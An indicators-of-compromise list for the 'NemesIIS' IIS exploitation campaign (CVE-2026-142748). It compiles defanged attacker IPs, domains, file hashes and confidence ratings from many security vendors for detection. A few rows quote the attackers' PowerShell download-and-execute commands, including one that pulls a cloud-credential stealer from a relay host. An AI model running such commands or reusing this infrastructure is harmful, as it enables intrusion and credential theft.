# Indicators of compromise: CVE-2026-142748 (NemesIIS)

Indicators are defanged here (`[.]`, `hxxp`). The script uses the refanged values.
Random parts change on every host, so match on the fixed parts.

Sources (links and how each was checked: [SOURCES.md](SOURCES.md)): **MS** = Microsoft MSRC,
**FE** = Field Effect (updated 2026-12-11), **R7** = Rapid7 (2026-12-09, updated 2026-12-11), **H** = Huntress blog and
IOC CSV (2026-12-10), **A** = Acronis TRU (advisory and the "48 hours in" post, 2026-12-10), **K** = Kaseya (updated 2026-12-11), **AW** = Arctic Wolf (own telemetry and malware analysis, 2026-12-09, updated 2026-12-11),
**TS** = TrustedSec, **SO** = Sophos X-Ops IoC CSV (2026-12-10), **BD** = Bitdefender IoC CSV (2026-12-10), **SR** = SOCRadar (staging-server write-up),
**NA** = N-able MDR (first-hand, 2026-12-09, updated 2026-12-11), **MSB** = Microsoft Security blog on ARTEX (2026-12-11), **360** = Qihoo 360 antivirus team (WeChat, about 2026-12-11/12; third-party, not independently verified), **HL** = HoneyLabs honeypot report (first-hand; live timeline, last entry 2026-12-12 12:15 UTC), **HR** = Hudson Rock (an exposed operator workspace, 2026-12-12), **EL** = Elastic Security Labs (own telemetry, 2026-12-10), **LV** = Lupovis (an operator's exposed server and its sensors, 2026-12-11), **CY** = Cynet (telemetry and investigations, 2026-12-10, updated 2026-12-11). FE also cites Sophos, Blackpoint Cyber and other researchers.

## How indicators are classified

1. **Vendor-validated** - IPs, domains, hashes, file/task/registry artifacts and command-line
   patterns from a first-hand vendor that observed or reproduced the activity. These fill the
   tables below; every row names its source.
2. **Community-observed** - behaviour widely reported but not independently validated, used only as
   low-confidence context. The scanner User-Agents in NEM-HTTP-007 are the clearest example.
3. **Engineering heuristics** - the behavioural rules (`NEM-HTTP-*`, `NEM-CORR-*`), built from the
   structure of the observed exploitation rather than from a vendor signature. They look for
   combinations of request features and never assert successful execution. See
   [Behavioural detection rules](#behavioural-detection-rules-engineering-heuristics).

## Network

| Indicator | Type | Context | Source |
|---|---|---|---|
| 38.107.226[.]234, 23.166.88[.]228, 68.168.29[.]23, 67.220.72[.]79 (corrected by R7 on 2026-12-11; was 67.220.7[.]79), 23.166.88[.]28, 38.114.120[.]119, 38.91.106[.]108, 38.75.137[.]171, 68.168.29[.]21, 23.166.88[.]129, 169.197.142[.]15, 67.220.73[.]34, 38.143.66[.]60, 67.220.85[.]202, 68.164.5[.]119, 38.91.107[.]112 | IP | Exploitation source IPs | R7 |
| 91.224.92[.]155, 211.167.49[.]15, 104.248.167[.]239, 64.227.29[.]56 | IP | Exploitation source IPs added in Rapid7's 2026-12-11 update | R7 |
| 2.59.219[.]38, 23.95.190[.]126, 38.55.133[.]238, 38.60.235[.]144, 45.82.101[.]9, 46.36.35[.]71, 64.83.17[.]253, 64.120.92[.]37, 70.34.206[.]199, 84.32.70[.]155, 92.44.163[.]16, 103.142.212[.]35, 103.163.66[.]187, 117.238.234[.]161, 124.222.21[.]29, 130.12.182[.]25, 132.243.175[.]146, 140.235.39[.]236, 144.208.127[.]163, 146.70.147[.]23, 149.104.31[.]205, 149.104.83[.]63, 149.248.17[.]88, 151.243.18[.]14, 153.126.164[.]182, 162.35.108[.]23, 167.172.148[.]209, 177.231.251[.]14, 185.194.53[.]220, 198.104.107[.]142, 200.125.32[.]102, 206.238.180[.]72, 208.123.119[.]125 | IP | Payload and staging hosts that Sophos lists as "From Sophos telemetry" (downloads of `.exe`, `.dll`, `.ps1`, web shells, tunnelling tools after exploitation; ports vary) | SO |
| 38.33.137[.]145, 38.33.137[.]163, 38.33.129[.]162, 38.33.135[.]99, 212.83.162[.]37, 104.223.123[.]137, 154.66.106[.]155, 91.92.43[.]233, 149.71.98[.]81, 177.72.161[.]228 | IP | Bitdefender telemetry: stager and beacon hosts (the `38.33.129[.]162` and `38.33.135[.]99` hosts also on SQL Servers without IIS), payload hosts for the `nvm.exe` dropper, the `file.exe` loader and `svchost.exe` implants, a scanner source and a hands-on follow-on source | BD |
| 87.118.88[.]159:8000, 132.243.166[.]7 | IP | Bitdefender telemetry, rows from 2026-12-10/11: payload host for the Chrome-1 miner loader (certutil download) and payload host for `VMware.exe` (saved as `v.exe`) | BD |
| 193.239.166[.]54:81, 194.36.178[.]241 | IP | C2 of `nms_stage.exe` (ftp `upsupx3.txt`, `/ip`, `/report`), rows in the Huntress CSV added after 2026-12-11 | H |
| neme.excellentboy[.]xyz, exoticamart.oss-ap-southeast-1.aliyuncs[.]com | Domain | Payload host for `nemesiis.exe` and `msedge_http.dll` (also in the Sophos telemetry CSV); attacker-created Alibaba OSS bucket for `ml.ps1` payloads. Block the bucket, not the provider | BD, SO |
| 103.96.1[.]40, 103.96.1[.]50 | IP | Initial access to a Weaxor ransomware victim (first probe 2026-12-09 15:27) | 360 |
| 157.254.222[.]237, 95.137.214[.]89 | IP | Source of the `X-Cmd` PoC variant in a Sorry ransomware case (2026-12-11 00:17); 95.137.214[.]89 is listed without a role in the summary used | 360 |
| 111.55.75[.]72, 47.94.191[.]186, 47.76.167[.]113 | IP | Scanners on shared or dynamic ranges (mobile carrier, cloud provider): `X-Marker` check-mode PoC (2026-12-11 01:02) and `NEMESIIS-RCE` mass scan (02:07). **Low confidence, expiry 2027-01-10; on their own they report Medium / Low. Not for permanent blocking** | 360 |
| 45.67.86[.]85 (serves `client_console.exe`), 77.239.124[.]139:6488 (`/v1/bootstrap`), 23.148.180[.]192:19199 (`/updates/check`) | IP | Payload and C2 hosts, 2026-12-11/12: `client_console.exe` saved in `C:\windows\temp` and started; a PowerShell agent loader; the agent's C2 (AES-CBC and HMAC-SHA256, check-in every 10 seconds) | HL |
| 217[.]154[.]63[.]180, 159[.]223[.]213[.]65, 87[.]83[.]64[.]13, 107[.]172[.]10[.]154, 189[.]24[.]66[.]66, 202[.]79[.]161[.]61, 68[.]64[.]181[.]203, 156[.]67[.]218[.]37, 38[.]60[.]125[.]177, 180[.]210[.]220[.]54 | IP | Exploit senders that ran commands or dropped files afterwards (2026-12-09 to 12): a certutil download of a miner, a PowerShell loader, the `WebGrease.Ext.dll` module, `PotatoRun.exe`, recon commands | HL |
| 167[.]86[.]122[.]185, 54[.]46[.]68[.]6, 8[.]218[.]234[.]140, 23[.]81[.]40[.]18, 49[.]51[.]252[.]22, 125[.]115[.]119[.]160, 31[.]40[.]205[.]155, 104[.]248[.]198[.]37, 68[.]183[.]10[.]174, 188[.]166[.]103[.]124, 85[.]155[.]15[.]124, 178[.]128[.]246[.]176, 188[.]166[.]86[.]210, 87[.]98[.]227[.]134, 167[.]71[.]76[.]59, 152[.]42[.]129[.]76, 164[.]90[.]193[.]86, 167[.]71[.]73[.]75, 178[.]128[.]246[.]40, 164[.]90[.]203[.]159, 104[.]248[.]82[.]37, 134[.]122[.]55[.]196, 159[.]65[.]205[.]31, 167[.]71[.]2[.]78, 68[.]183[.]14[.]6, 142[.]93[.]230[.]107, 159[.]223[.]214[.]172, 159[.]223[.]219[.]212, 188[.]166[.]109[.]9, 34[.]101[.]232[.]26, 34[.]105[.]195[.]128, 34[.]107[.]97[.]40, 34[.]12[.]146[.]108, 34[.]128[.]104[.]90, 34[.]128[.]76[.]186, 34[.]14[.]192[.]89, 34[.]146[.]251[.]112, 34[.]147[.]230[.]113, 34[.]150[.]53[.]32, 34[.]153[.]185[.]3, 34[.]180[.]127[.]171, 34[.]84[.]110[.]70, 34[.]84[.]178[.]251, 34[.]84[.]236[.]85, 34[.]87[.]221[.]122, 34[.]92[.]109[.]73, 34[.]92[.]117[.]25, 34[.]92[.]187[.]244, 34[.]92[.]77[.]26, 34[.]93[.]254[.]86, 35[.]197[.]168[.]49, 35[.]200[.]45[.]59, 35[.]204[.]214[.]57, 35[.]229[.]144[.]230, 35[.]241[.]105[.]140, 35[.]243[.]124[.]230, 182[.]134[.]26[.]223 | IP | Exploit senders that only sent marker or validation checks (2026-12-09 to 12), mostly DigitalOcean and Google Cloud. **Low confidence, expiry 2027-01-10; on their own they report Medium / Low. Not for permanent blocking** | HL |
| aic2.fuckapt[.]com | Domain | Dropper host: `/nim142748/check_in?os=windows&arch=amd64` and `/gorstatic/x9k`, fetched with an `X-Implant-Token` header | HL |
| mine.c3pool[.]com, pool.supportxmr[.]com | Domain | Monero pools of the XMRig 6.27.0 dropped as `C:\Windows\Temp\svchost.exe` (TLS; wallet in the command-line table) | HL |
| files.catbox[.]moe | Domain | Public file host; `coa1bx.dll` (the XMRig) fetched with certutil. Alone Medium / Low, like `filebin.net` | HL |
| 64[.]204[.]80[.]111, 144[.]76[.]60[.]58, 221[.]121[.]2[.]177, 94[.]183[.]156[.]20, 89[.]39[.]66[.]235, 81[.]22[.]193[.]248, 185[.]23[.]253[.]98, 217[.]138[.]201[.]140, 9[.]247[.]136[.]111, 45[.]61[.]129[.]114, 198[.]200[.]58[.]21, 158[.]247[.]202[.]78, 203[.]91[.]76[.]102, 183[.]82[.]123[.]79, 51[.]15[.]109[.]222, 8[.]221[.]108[.]61, 59[.]110[.]156[.]10, 204[.]12[.]163[.]85, 201[.]235[.]66[.]22, 111[.]124[.]198[.]113, 103[.]40[.]14[.]87, 171[.]232[.]252[.]238, 120[.]199[.]9[.]131, 110[.]42[.]32[.]117, 47[.]79[.]86[.]207, 111[.]170[.]153[.]149, 8[.]138[.]87[.]19, 43[.]226[.]58[.]240, 94[.]103[.]168[.]97, 222[.]138[.]96[.]137, 36[.]154[.]76[.]210, 31[.]24[.]80[.]50, 117[.]187[.]184[.]207, 116[.]62[.]4[.]149, 58[.]87[.]96[.]44, 114[.]66[.]36[.]40, 43[.]163[.]227[.]71, 152[.]233[.]30[.]18, 103[.]88[.]33[.]101, 185[.]229[.]190[.]98, 144[.]52[.]87[.]41, 82[.]156[.]215[.]91, 180[.]188[.]16[.]105, 51[.]75[.]116[.]50, 156[.]234[.]168[.]2, 144[.]52[.]87[.]11, 155[.]117[.]98[.]101, 104[.]233[.]151[.]35, 68[.]221[.]224[.]102, 198[.]38[.]83[.]6, 191[.]101[.]130[.]216, 102[.]220[.]160[.]82, 77[.]74[.]96[.]2, 146[.]4[.]7[.]30, 188[.]166[.]25[.]149, 136[.]244[.]112[.]248, 103[.]121[.]91[.]75, 149[.]104[.]78[.]225, 83[.]96[.]72[.]1, 188[.]190[.]31[.]57, 172[.]105[.]169[.]125, 196[.]206[.]225[.]68, 196[.]206[.]225[.]70, 185[.]211[.]100[.]226, 105[.]66[.]133[.]67, 42[.]61[.]41[.]5, 106[.]51[.]68[.]70, 72[.]2[.]1[.]24, 91[.]231[.]186[.]50, 159[.]65[.]135[.]219, 189[.]105[.]65[.]64, 210[.]1[.]226[.]5, 66[.]154[.]101[.]49, 47[.]243[.]64[.]18, 177[.]11[.]55[.]112, 38[.]98[.]2[.]33, 38[.]98[.]2[.]44, 67[.]205[.]0[.]146, 170[.]39[.]193[.]185, 176[.]52[.]129[.]69, 111[.]93[.]127[.]58, 120[.]29[.]5[.]1, 189[.]172[.]26[.]35, 181[.]193[.]33[.]234, 64[.]89[.]161[.]7 | IP | Sophos telemetry, rows the CSV gained after 2026-12-10: payload and staging hosts (downloads of `.exe`, `.ps1`, web shells, tunnelling tools; ports vary), read from the original CSV on 2026-12-11 | SO |
| 198.211.100[.]122 (ports 80, 8000, 8080) | IP | Staging and payload server that SOCRadar examined (privilege-escalation tools, web shell dropper) | SR |
| 3024601841 (decimal form of 180.71.194[.]241), port 1999, path `/c` | Command line | `iWR -USEb hxxp://3024601841:1999/c\|ieX` run through `cmd /c start /b powershell`; the dotted address does not match a search | FE (update 8) |
| 23.166.88[.]6 | IP | Exploit source, in-process probe that adds an `X-Marker` response header (2026-12-09 08:56 UTC) | FE |
| 38.33.137[.]165 (ports 21053, 30858) | IP | Cobalt Strike C2 / loader host | R7 |
| 149.104.111[.]71 | IP | Variant D loader (`/x`, `/nw.exe`, `/hit`) | FE |
| 179.43.175[.]22, 179.43.175.22.nip[.]io | IP / domain | Variant E (`avkiller_2d.zip`, `v8agent.exe`) | FE |
| 45.248.9[.]172:8518 | IP | `cve.exe` download | FE |
| 45.86.68[.]64 | IP | `1.ps1` in-memory loader | FE |
| 132.243.175[.]158:8008 | IP | Payload source | FE (Sophos) |
| 129.226.91[.]205:8081 | IP | PowerShell reverse shell | FE (researchers) |
| 38.102.85[.]181 | IP | Invoke-ConPtyShell host | FE (researchers) |
| 45.39.198[.]18, c05.45-39-198-18.sslip[.]io | IP / domain | `install.ps1` source / C2 | FE (researchers) |
| filebin[.]net/nemesiis2026/ | URL | Script staging | FE |
| 888317[.]xyz | Domain | TDGate C2 | FE (Blackpoint) |
| td-pool-01.f1push-eino.workers[.]dev | Domain | TDGate config | FE |
| gulf.moneroocean[.]stream:443 | Domain | Mining pool | FE |
| kaquanhao.oss-cn-hongkong[.]aliyuncs[.]com | Domain | NukeRAT download | FE (researchers) |
| `/Swagger/Display/ver2/v9.26/cloud/2A8GE`, `/Swagger/Define/ver2/v4.01/cloud/XLNZ7` | URI | Cobalt Strike GET/POST | R7 |
| `Mozilla/5.0 (Windows; U; Windows NT 5.1; fr; rv:1.9.2) Gecko/20100115 Firefox/3.6` | User-Agent | Cobalt Strike beacon | R7 |
| 180.71.194[.]241:4999, :5999 (`/s`) | IP | Miner installer script | H, K, AW |
| 134.255.225[.]217:8082 | IP | `netsrv.exe`, `tesst.json` miner config | H, AW |
| 38.242.137[.]130:7000 | IP | `netsrv.exe` download, miner pool | H, A |
| 104.243.43[.]115:443 | IP | Private mining pool | H |
| 149.56.17[.]168:8384 | IP | `Administrator_svc.ps1`, `recovery-stage.ps1`, `EfsRuntime.cs.gz` | H |
| 59.96.60[.]100:6767 (`/f`) | IP | Batch script `f` (miner install) | H |
| 95.179.136[.]140:8443 | IP | Cobalt Strike command server | A |
| 144.31.6[.]10:7444, :443 | IP | PowerShell reverse shell controller | A |
| 130.94.109[.]54 (`/x.ps1`) | IP | PowerShell download cradle, saved as `C:\Windows\Temp\b.dat` | A |
| 182.255.88[.]100 (`/install-1.bat`) | IP | Batch download with certutil | A |
| 2.57.122[.]129:9099 (`/inst<digits>.hta`) | IP | HTA payload run by `mshta.exe` | A |
| 130.94.92[.]168 (`/test.txt`), 151.2.181[.]218:443 | IP | Miner infrastructure (pool or proxy) | A |
| un.info[.]np | Domain | Hosts an ASPX web shell | H |
| pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev | Domain | `agent-windows.exe` miner agent | H |
| webcast-lou-operating-fellowship.trycloudflare[.]com, friend-longest-interested-clients.trycloudflare[.]com | Domain | Second-wave / new-wave payload delivery | A |
| 64.176.59[.]221, 23.94.252[.]94 | IP | Exploitation sources (IPS logs) | NA |
| 68.164.5[.]179 | IP | Target of 90 repeated connections from the Python implant in one case (role not stated: Moderate confidence) | NA |
| proxy2.plexmex1bcd[.]tech | Domain | Host the embedded Python implant connects to | NA |
| 43.163.227[.]71:443 | IP | HTTP POST beacon sending host details as JSON (already listed from Sophos) | NA, SO |
| 186.240.199[.]73, 69.48.229[.]90:443 (`/main.exe`) | IP | Payload hosts in Elastic's post-exploitation telemetry | EL |
| 149.104.111[.]81 (`/x`, `/x/<hex>`, `/nw2.exe`) | IP | Loader host (also in the Sophos CSV, without a telemetry note) | EL, K |
| 179.43.140[.]215 | IP | Exploit source | A |
| 172.245.80[.]44:443 | IP | C2 of the `nms` cloud-credential stealer | A |
| 141.95.72[.]59:443, 15.235.234[.]199:443 | IP | Hosts of the `netsrv` miner cluster | A |
| 38.76.210[.]37:4434 | IP | WDSEnum C2 | A |
| greedycat.oss-cn-hongkong[.]aliyuncs[.]com | Domain | OSS bucket hosting the WDSEnum side-load. Block the bucket, not the provider | A |
| relay.coral-86.eu[.]org, nemesis-relay.coral-86-2.workers[.]dev, nemesis-relay.infraestrutura-dab.workers[.]dev | Domain | Relays of the `nms` / `nc.ps1` stealer, which takes AWS IAM role and ECS credentials: `iex((iwr -usebasicparsing hxxps://relay.coral-86.eu[.]org/nc.ps1).content)` | A, K, SO |
| openclowrestui[.]com | Domain | Operator panel (`/api/v2`, `POST /api/v2/generator/builds`) | LV |
| localaiphotoshop[.]com, near-copper-alligator.myfilebase[.]com (an IPFS gateway host serving two payload CIDs) | Domain | Hosts in Elastic's indicator list (both also in the Sophos telemetry CSV) | EL, SO |
| docushare.b-cdn[.]net (`/GetDocumentByName.php?path=abc.zip`) | Domain | CDN host serving an archive. Moderate: the name matches a commercial product | EL |
| downlsrv[.]com | Domain | In Kaseya's 2026-12-11 update and the Sophos telemetry CSV. Moderate: Kaseya does not say whether it saw it itself | K, SO |
| 211.167.38[.]218, 211.167.38[.]226 | IP | Exploit sources that sent PowerShell-downloader requests | AW |
| 130.94.37[.]220 | IP | TdAgent stage 1 distribution host | AW |
| 149.104.111[.]81 (`/nw2.exe`, `/hit`, `/x/fa37eeab`, `/xt/`), 167.172.148[.]209 (`/7d7f94ffc8.ps1`) | IP | Already listed; Arctic Wolf saw both itself: the TdAgent loader host, and the server of the second-wave ransomware script | AW |

N-able also lists public Ethereum RPC endpoints (`eth.drpc[.]org`, `rpc.flashbots[.]net`, `rpc.mevblocker[.]io`,
`eth.merkle[.]io`) that the implant queries. They are real services, so they are not indicators here (N-able: "alert on
the source process, not the hostname").

Arctic Wolf also lists `webhook[.]site` and `ntfy[.]sh` (public services the attackers used for reconnaissance and
data theft), two shared Cloudflare addresses (`172.64.80[.]1`, `172.67.170[.]157`) and `186.190.215[.]154` ("role not
established"). They are not indicators here.

A match on an IP or domain is reported at **Moderate** confidence (`NEM-NET-001`): addresses change hands and hosting
is shared, so one network match is a lead, not proof. A match only on the public file-sharing service `filebin[.]net`
is Medium / Low. A host that an attacker made on a shared service (a `workers.dev` relay, an OSS bucket, an IPFS
gateway host) is listed by its exact name and rated like any other host; the service's own domain is never listed.

## File hashes (SHA-256)

| Hash | File | Source |
|---|---|---|
| 49802358d111c1e28a9919f50cc3e42f146381ec27bf3135c32035866ff3f377 | Wmdrb (Cobalt Strike loader) | R7 |
| 92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd | Variant D loader script | FE |
| f004643fe2538eae4051661e0a567498d46c81c934bf0e0a8ea2ed454e39cc41 | nw.exe (TDGate RAT / miner) | FE |
| 848b00a1917641c94c516f7df6f76cd15430067227fdcb8dbefb75645c8f2259 | cve.exe | FE |
| 64e12790ce9c2034a88f5ab07bbce5ff7f44a0709e06b908a52df239b0ab8cdb | WINMM.dll (side-loaded) | FE |
| 9783cdd475c54ec21a035b5035c80329fa14be830c71c7c133de06ed98ad86d8 | zoom.exe (legit signed, used for side-loading) | FE |
| a976f0d51770b827dc18a34203d5553d09c95834183e8a614b648ce5f8963e01 | config_oegzvp.tmp (encrypted payload) | FE |
| 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2 | `netsrv.exe` / `netsvc.exe` miner, build 1 | H, A |
| 29034afdc04c9ba19b0c14c4f62ac3adecebd161366f4dcb511f170b47bc4faa | `netsrv.exe` / `netsvc.exe` miner, build 2 | H, A |
| 958313a5d79f9746dfc993f86b27f14a5b1afde8828c4ce6b1a250317eb2a93e | Self-reinstalling implant `winsvc.exe` (`v8agent.exe`) | A |
| d41acb9630a515b755b0bd6d4206c918ac701d14f8ed506f253a3aa0a669bb15 | XMRig miner `w01cf.exe` | A |
| df5468167984d614cec6098674b7605c0fd19d6028c932d1565e2d13392a63b5 | Web-shell writer `exi6jlu.exe` | A |
| a7692814db37ec6303d619f95f42d0448986cd588cd896613f4cc2111a983e53 | Password-stealer agent `p.ps1` | A |
| b4997b6a00218a8294a8e43de523380abcf70da14fe68ea6ee3ff9935fab92fe | Small PowerShell stager `C:\ProgramData\b\p.ps1` | A |
| 1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0 | `recovery-stage.ps1` | H |
| 1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96 | `Administrator_svc.ps1` | H |
| 3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb | Batch script that installs the `netsrv` miner | H |
| 5ca0e85ccae777ee3e0ffcf3588bc7fe03229753f4e9e49331426ef7a28c1257 | NukeRAT payload (kaquanhao OSS) | H |
| 904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9 | `EfsRuntime.cs.gz` | H |
| 90a17fd47fe1042cd86ae32fba8d9a5ccdef6162578d9c384fe534112700fb64 | `Invoke-ConPtyShell.ps1` | H |
| 99d8cac47b4375cc521d625fdbb3ef80dd735fb0b698c79b5d43dac1fb974820 | ASPX web shell | H |
| 9a8e9d587b570d4074f1c8317b163aa8d0c566efd88f294d9d85bc7776352a28 | `godpotato-net4.exe` | H |
| 9b37d451a5ff56a337a5398713326e98b07f70c672e3a1fd642dfc68a016d97b | `agent-windows-stable` Rust miner dropper | H |
| a50d9954c0a50e5804065a8165b18571048160200249766bfa2f75d03c8cb6d0 | Malicious `svchost.exe` | H |
| 7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe | `FinalNimAgent.exe` | H |
| b97191ad4bdd5a681304d037e1d09870dca0a82a7c35f98cdc69b3b53c770410 | `winhost.exe` from 130.12.182[.]25:8080 | SO |
| 0c1abd84493b0f6b8599c643fdfa448c3f48b50035f2df16e09f4d1f803e39b7 | Ransomware detected as Mallox (`svchost.<5 random>.exe` in System32; sample not analyzed) | BD |
| 56813d5b3e613d332cb471b1a777c111a87cb16bfa568a23b639f7bc16b17666 | `nvm.exe` dropper from 212.83.162[.]37 | BD |
| bfb26c32a47b6ddd438b9073067353a3b7dc8083402e7cb5b2330ff89fde023d | `file.exe` shellcode loader from 104.223.123[.]137 | BD |
| d245e274640e14121fed06ae492cae09832a07cf156deb44690796f75e37ba08 | `Chrome-111.exe` miner loader from 87.118.88[.]159 | BD |
| 1124fd548bb00538ffc65f1f4c90bbf61adee6f029abb3190b52a507576fb943 | `v.exe` (`VMware.exe`) from 132.243.166[.]7 | BD |
| 802d0178d4577b71094561bf590cb682c0fb4fcb8d5797e6ad4c2ade4f23edb9 | `1.ps1` from 45.86.68[.]64 | H |
| 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a | `nms_stage.exe` | H |
| 0736c6871a9076b9efedb334fb7786aa34cb0d598667703e3fe680c21e30b925 | XMRig 6.27.0 (config built in) dropped as `C:\Windows\Temp\svchost.exe` | HL |
| ad90a97ca1a0e3dbd12fb7ef43447904982168fc577dbc08fa466fabe97cfe17 | `WebGrease.Ext.dll`: a gzip .NET HTTP module that runs parameter `c` through `cmd.exe /c` for requests with `X-S: k7d2x` | HL |
| 614d9655e4b4b5378a071b05249325c0458f56c2619e591073320fbbe4570903 | Listed by Sophos telemetry without a file name | SO |
| ff831846e0d711dd62e52d67d5c227eba485ce13a2ca2e7df43a1afc39830fee | Listed by Sophos telemetry without a file name | SO |
| 283ef4e594e3734351c9a194282f0fde0d33f5858d6fb0c540c96a30fa61af9a | Listed by Sophos telemetry without a file name | SO |
| 06976b61abf2984b2640788c1c97b719aa61cd9db54c8d483356d68d39c82511 | Listed by Sophos telemetry without a file name | SO |
| 8e096c05848226d78dd348d8a8697ac424314fe5428233576eb0cd1a9cb87304 | Listed by Sophos telemetry without a file name | SO |
| 02c0fd66befa3ef31122fa7dcecf43510c1f067e93e43a0427ef98a72bcdecb0 | `default_jsbg.ashx` encrypted web shell (hash computed by Field Effect from the Base64 in the command) | FE (update 8) |
| 86c594cadd28bae02a1e24e70b1de54e0858cd0cdc6f54047fba80a5924ed60b | `EfsPotato.exe`, public tool or dropper found on the SOCRadar staging server | SR |
| 8524fbc0d73e711e69d60c64f1f1b7bef35c986705880643dd4d5e17779e586d | `ps64.exe (PrintSpoofer x64)`, public tool or dropper found on the SOCRadar staging server | SR |
| be02ad3f4d5a213a1e081ed5760cc0f062dc1cd60d259c45cde1b02f3d934bf4 | `psp2.bin (PrintSpoofer .NET port)`, public tool or dropper found on the SOCRadar staging server | SR |
| 95b115038debcff42c6fe6cf1a89e4072b3e03f360ef62460cffcf7f5f4bdda7 | `pnp46.exe (PrintNotifyPotato)`, public tool or dropper found on the SOCRadar staging server | SR |
| 162e733b7faacddeb01319ad7a35c05aca5954a2832e1b23aad39ec49f6138b2 | `i4610_pnp.dll / i4610_PNP360.dll (PNP360)`, public tool or dropper found on the SOCRadar staging server | SR |
| 5291c6505d50e3d5797084929f250adddcc36f926bbe1bcf56af46c3bdae513c | `mrsx.exe (named pipe impersonation tool)`, public tool or dropper found on the SOCRadar staging server | SR |
| 32265dba6092b3a07215cf747b4b74b5102c71121dbc517b536d1c8a2dc6e067 | `d.exe (named pipe impersonation tool)`, public tool or dropper found on the SOCRadar staging server | SR |
| feddb10673b1a06b53de61fd871c66f13b199244ad3a58686a4d834674837838 | `payload.ps1 (web shell dropper)`, public tool or dropper found on the SOCRadar staging server | SR |
| 0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3 | `tesst.json` miner config | H |
| a07b4c8cb8c9703ea2a93e02f8e37c18b2c1ded8a01c35061abc8aafd6749636 | Listed in the Huntress CSV without a description | H |
| 4f14d3ba90654680292653715e6ce5995b5f5cc7a66a9c7520b3be39ffe5c918 | `svhost.exe` loader | NA |
| b4e7a8e32430b0b23844318ee88e34e5a7c2faa1cb632852d1fb4556fe3ae5c7 | Unpacked RAT (C2 endpoints `bots/register`, `bots/poll`, `bots/result`) | NA |
| 42f6ad2519861fa5a4b95ec8bebc6f37c600c6f68acccb1410e0becf990603c7 | `zoom.exe` temporary file, the decrypted second stage | EL, A |
| 874821f875cd379afcc8a041aeae03233b1ca38e70ce813f1695253ba9ba3235 | `agent.exe` / `logon32.exe` | EL |
| d5046cdc58e9defb778d7c2eda85fcabf03d50dfd8f9cefb3b1f5b03fe1718ec | `D1.exe` | EL |
| 359da271d6edf327c626a7048780f8eaa30f4df0564da5d905686b8b4afe4d64 | `D2.exe` | EL |
| 69c51deecd92d7b1be6436d8fd81c49a6e6a6e4298210cf1dd13331647eb63b1 | `D3.exe` | EL |
| 2f87b0754e7e7dae88e753e29a890d65f0c3edcb6fe688fc97fd8237afb71495 | `D4.exe` | EL |
| d68da6f6700869d5bae41a9df9eb88ae2c6d58fa3ca57f527e7d3ee9e8f83bc8 | `C.exe` | EL |
| 9f43186ff13c5ff299c1b52b7ba1bfb82f7a48c7cd9620c9d66a58b99a565363 | `S2.exe` | EL |
| 10c58333f032cb49dc5762472184b66505cc975b1897056dd27f07eb2d294b2c | `ayalwt.dll` | LV |
| f93c03e96ae19053fd74d169acc4785889d361942afb0dea11de94ae26872476 | `kjdaajlxp.dll` | LV |
| 87c3415fb09ef45b154ec20a18abdb8a7ee1918ae83f0c9670f5040355bc6429 | `axfyti.dll` | LV |
| 2ce7cee27db44244b8c782f6873eecf1027600c5862946ef93a8243f15abd527 | `npp.nzp`, the Notepad++ backdoor package in `C:\ProgramData\MSAgent` | LV |
| 257d7f44fca6e5b99af399ad4640d3f6eabcbcd3313cafde6ea5bc5d4daf2d90 | `gp2.exe` | LV |
| 78fad8d511290c6a6dfdb94d15e3d7e558b4eeaaf3ad373c4df2d9cb8ae3f9a5 | `ps2.exe` | LV |
| c1a5c7c09fd05faa94973c9015c195a629c05c9525621826978274c9c210ad0c | `ps64j.exe` | LV |
| d9fff802b2390e45d803a770a2264a0544945ada52fd0203ef5d55c4ef39a0bc | `agent.exe` of the WinHost crew (Go) | LV |
| 54d64779b155cfc8a972ce4ffa35174e48790ada4f862a39aaef402e3b917009 | `winaie.msi` of the WinHost crew | LV |
| f7ad94dd80c54168eb486024dd143143543c0e930e4d6789d37b49c3d4088579 | `avkiller_2d.zip` / `a.zip` | A |
| 70845295fef0c8939d1e3ee5700558f5a941b4fb680a1b899063cb0a26904f64 | Dropped driver | A |
| f83560719a0054cb9911811372d0fcb2d8b3704d30c5503cd0aeeccda3dc6b4b | Dropped driver | A |
| d2fcf28897ddc2137141d838b734664ff7592e03fcd467a433a51cb4976b4fb1 | `wx.exe` miner in `C:\ProgramData\b` (rig ID `nz-%COMPUTERNAME%`) | A |
| 27b17a1ebe7ce651ece0cb3a4992c8e696e0d83703613adb97f9b1446bd65768 | `grs.exe`, run as `grs.exe -cmd 'cmd /c whoami'` | CY |
| 241e5259ce7f12e1b92d8cd6c60496ddd027bbb089955830415a561a1bb1119f | `nw2.exe`, the TdAgent backdoor (Rust) | AW |
| 358484b3cd2d1c737197a8ece8b174d0c4a981154a95dc81aaead02e50c0a5c3 | `stage1.txt`, the TdAgent PowerShell loader | AW |
| a7ec1c094397b6c44e12d282254efd2c9e887cc3152a6ff22fd26c252db9b98c | `x_fa37eeab7b.txt`, a loader variant | AW |
| 405b5839743f27d94390017b9c049eb370338f44cf4dc170a717a2d7d5aaa306 | `xt.txt`, a test beacon | AW |
| 9546cd1caad69b97165ff260f7b779deb39a2834f73bf689e197c4a5b9a2ba85 | `.X19841f-u`, a file TdAgent drops in Temp | AW |

A hash match is reported as `ConfirmedArtifact` / High confidence (`NEM-HASH-001`): the file is a known malicious
file. It does not show which vulnerability brought it there.

360 also lists the MD5 `c130b2232e6b2370bb7cc4ebbb370421`. The script matches SHA-256 only, so it is listed here
and not matched. The same goes for the MD5 and imphash Arctic Wolf gives for `nw2.exe` and its JA3 fingerprints.

## Host: files, tasks, registry

| Indicator | Context | Source |
|---|---|---|
| `n<12 hex>.txt` (`nf54ee217e38e.txt`, `n9d5927284cf2.txt`) in `%TEMP%`, `C:\Windows\Temp` or the app pool's Temp | Write-probe leftovers | 360 |
